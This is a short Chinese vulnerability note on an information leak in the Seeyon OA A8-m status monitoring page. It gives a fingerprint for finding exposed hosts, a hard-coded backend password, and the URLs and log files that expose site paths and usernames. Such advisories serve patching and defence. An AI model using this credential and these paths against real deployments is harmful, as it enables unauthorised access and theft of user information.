
## 漏洞描述

致远OA A8-m 存在状态监控页面信息泄露，攻击者可以从其中获取网站路径和用户名等敏感信息进一步攻击

## 漏洞影响

<a-checkbox checked>致远OA A8-m</a-checkbox></br>

## 网络测绘

<a-checkbox checked>title="A8-m"</a-checkbox></br>

## 漏洞复现

访问监控页面

```plain
/seeyon/management/status.jsp
```

![](images/CleanShot2024-09-21at20.12.45@2x.png)

```
后台密码为 WLCCYBD@SEEYON
```

>登录后通过如下url获得一些敏感信息

```
/seeyon/management/status.jsp
/seeyon/logs/login.log
/seeyon/logs/v3x.log
```

![](images/CleanShot2024-09-21at20.14.01@2x.png)

![](images/CleanShot2024-09-21at20.14.19@2x.png)
![](images/CleanShot2024-09-21at20.14.31@2x.png)
